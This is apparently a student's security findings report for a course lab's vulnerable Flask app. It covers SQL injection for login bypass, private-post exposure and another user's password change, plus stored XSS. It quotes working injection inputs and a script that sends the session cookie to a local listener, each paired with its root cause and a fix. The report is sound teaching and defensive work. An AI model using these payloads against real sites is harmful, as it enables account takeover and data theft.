# Security Findings

This document expands on the four findings from my CS 458/558 project at Binghamton University. The analysis uses the course-provided Flask application with its sample accounts and posts.

The inputs and explanations below come from my project write-up. The mitigation examples are recommendations for the existing lab; implementing the changes and adding regression tests are planned next steps.

| ID | Affected feature | Finding |
| --- | --- | --- |
| F-01 | Login | SQL injection bypasses the password check. |
| F-02 | Post search | SQL injection exposes private posts. |
| F-03 | Password updates | SQL injection changes another user's password. |
| F-04 | Profile descriptions | Stored XSS exposes a JavaScript-accessible session cookie. |

## F-01: Authentication Bypass Through SQL Injection

**Affected component:** `authenticate()` in `app.py`.

### Lab Input

```text
username=Bob
password=' OR '1'='1
```

### Root Cause

The application builds the login query by joining the username and password directly with the SQL text. This allows input values to become part of the query's instructions.

The `remove_semicolon()` function only removes semicolons. It does not prevent the quotes and `OR` condition in the password from changing the query:

```sql
SELECT * FROM users
WHERE username = 'Bob' AND password = '' OR '1'='1';
```

SQL evaluates `AND` before `OR`, so the condition is equivalent to:

```sql
(username = 'Bob' AND password = '') OR ('1'='1')
```

The second condition is always true, so the query returns rows from the populated lab database. The application accepts the login when `len(results) > 0`, then uses the submitted username to create the session.

I placed the input in the password field because the username is also used in the query that creates the session. Keeping `Bob` as the username avoids changing that second query.

### Impact

A user can log in as Bob without providing Bob's actual password. The application treats a successful query result as proof that the submitted account was authenticated.

### Screenshot

![Bob's authenticated profile](screenshots/01-login-result.png)

*Figure 1. Bob's profile displayed during the documented login-bypass demonstration.*

### Recommended Mitigation

Use a parameterized query so the database treats the username and password as values:

```python
cursor.execute(
    "SELECT * FROM users WHERE username=? AND password=?",
    (username, password),
)
```

This example preserves the lab's existing password check while addressing SQL injection. The session-creation query should also use parameters.

## F-02: Private-Post Exposure Through SQL Injection

**Affected component:** `search()` in `app.py`.

### Lab Input

```text
search string=%') --
```

### Root Cause

The search query combines user input with SQL that searches post bodies or usernames and requires `share = 'yes'`. The `remove_and_or()` function removes semicolons and the standalone words `and` and `or`, but it still allows quotes, parentheses, and the SQL comment marker `--`.

The input closes the first `LIKE` string and its surrounding parenthesis. The comment marker then removes the remaining conditions from the effective query, including the public-post restriction.

The resulting SQL is equivalent to:

```sql
SELECT * FROM posts WHERE (body LIKE '%%')
```

The wildcard matches the post bodies in the sample database. Since the visibility condition is no longer evaluated, private posts are included in the results.

### Impact

A logged-in user can view David's and Ella's private posts along with the public posts. The privacy check is part of SQL that user input can alter.

### Screenshots

![Normal public feed](screenshots/02-public-feed.png)

*Figure 2. The normal home feed displays public posts from Alice, Bob, and Charlie before the search results are displayed.*

![Search results containing private posts](screenshots/03-private-posts.png)

*Figure 3. Search results include David's and Ella's private posts alongside the public posts.*

### Recommended Mitigation

Bind both search values as parameters and keep the visibility condition in the SQL statement:

```python
cursor.execute(
    "SELECT * FROM posts WHERE (body LIKE ? OR username LIKE ?) "
    "AND share='yes'",
    ('%' + search + '%', '%' + search + '%'),
)
```

The input can then change what text is searched for, but it cannot remove the privacy condition. Blocking a few keywords does not provide the same separation between SQL code and data.

## F-03: Another User's Password Changed Through SQL Injection

**Affected component:** `update_password()` in `app.py`.

### Lab Input

The request is submitted from Bob's session:

```text
Old password=x
New password=hacked' WHERE username='Alice' --
Confirm password=hacked' WHERE username='Alice' --
```

### Root Cause

The application first checks that the new password and confirmation match. Both fields contain the same value, so this check does not stop the input.

The new password is then joined directly with the `UPDATE` statement before the original `WHERE` clause. The quote after `hacked` closes the password value, and the supplied condition selects Alice's account. The comment marker removes the original conditions for Bob's username and old password.

The effective SQL is:

```sql
UPDATE users SET password = 'hacked' WHERE username='Alice'
```

The `remove_select_insert()` filter does not prevent this because the input relies on quotes, a `WHERE` condition, and a comment marker that it allows.

### Impact

Bob's session can change Alice's password without providing Alice's credentials or Bob's actual old password. The session-derived username cannot protect the update when another input can replace the query's conditions.

### Screenshots

![Successful password update from Bob's session](screenshots/04-password-update.png)

*Figure 4. The application displays “Successful update!” while the Name field shows Bob.*

![Alice's authenticated profile](screenshots/05-alice-login.png)

*Figure 5. Alice's profile displayed during the subsequent login in the password-change demonstration.*

### Recommended Mitigation

Use a parameterized update that retains the session username and old-password conditions:

```python
cursor.execute(
    "UPDATE users SET password=? WHERE username=? AND password=?",
    (new_pw, user['username'], old_pw),
)
```

The database then treats the entire new password as a value. It cannot become a replacement `WHERE` clause. As with F-01, this example follows the existing lab schema and password-checking logic.

## F-04: Stored XSS in Profile Descriptions

**Affected component:** Profile-description rendering in the Jinja templates and the session-cookie configuration.

### Lab Input

The description field contains the following script from the original lab write-up:

```html
<script>new Image().src="http://127.0.0.1:9000/steal?cookie="+document.cookie;</script>
```

The captured cookie value is omitted from this repository document:

```text
session=[REDACTED_SESSION_COOKIE]
```

### Root Cause

The application saves the description in the database and includes it in pages that display user profiles. Those templates render the description using:

```html
<div class="h7">{{ user.description|safe }}</div>
```

The `safe` filter bypasses Jinja's automatic escaping for this value. The browser can interpret the saved script tag as part of the application's page and execute it when the description is displayed. This makes the issue stored XSS.

The SQL-oriented input filter does not make the description safe to render as HTML. Removing the final semicolon also does not prevent this JavaScript statement from running.

The script reads `document.cookie` and places its value in an image request to the local listener. Reading the session cookie is possible because the application sets:

```python
app.config['SESSION_COOKIE_HTTPONLY'] = False
```

### Impact

A user viewing a page containing the description can execute the stored script under the application's origin. In this lab, the script can expose the session cookie. A captured cookie may allow access to the associated account while the session remains valid.

### Screenshot

![Local listener with the request line redacted](screenshots/06-stored-xss.png)

*Figure 6. The local HTTP listener during the stored XSS demonstration, with the request line and cookie value redacted.*

### Recommended Mitigation

Remove `safe` from user-controlled descriptions so Jinja escapes the value in this HTML text context:

```html
<div class="h7">{{ user.description }}</div>
```

If HTML formatting is required, sanitize the description on the server using an allowlist of approved tags and attributes.

Enable HttpOnly for the session cookie:

```python
app.config['SESSION_COOKIE_HTTPONLY'] = True
```

HttpOnly prevents JavaScript from reading that cookie. Output encoding or appropriate HTML sanitization is still needed to address the script injection itself.

## Main Takeaways

- Parameterized queries keep user input separate from SQL instructions.
- Checks on account ownership and post visibility must remain outside the control of user input.
- Matching password fields and filtering a few keywords do not prevent SQL injection.
- User-controlled content needs appropriate output encoding or HTML sanitization before rendering.
- Cookie protection limits cookie exposure, while safe rendering addresses stored XSS.

## Next Steps

Implement the recommended changes, then add regression tests covering both the reported vulnerabilities and normal login, search, password-update, and profile behavior.
